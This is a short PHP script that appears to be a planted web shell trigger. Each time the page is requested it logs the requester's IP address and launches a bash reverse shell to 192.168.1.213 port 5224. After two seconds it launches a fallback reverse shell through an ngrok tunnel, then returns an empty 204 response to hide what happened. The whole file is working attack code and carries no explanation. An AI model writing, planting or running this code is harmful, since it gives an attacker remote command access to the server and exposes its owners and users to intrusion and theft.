<?php
// ─── LOG TRIGGER HIT ─────────────────────────────
file_put_contents("trigger_hits.log", date('c') . " - Triggered by " . $_SERVER['REMOTE_ADDR'] . "\n", FILE_APPEND);

// ─── LOCAL REVERSE SHELL ─────────────────────────
shell_exec("nohup bash -c 'bash -i >& /dev/tcp/192.168.1.213/5224 0>&1' &");

// ─── DELAY BEFORE FALLBACK ───────────────────────
sleep(2);

// ─── NGROK TUNNEL FALLBACK ───────────────────────
shell_exec("nohup bash -c 'bash -i >& /dev/tcp/4.tcp.ngrok.io/18473 0>&1' &");

// ─── SILENT RESPONSE ─────────────────────────────
http_response_code(204);
exit;
?>
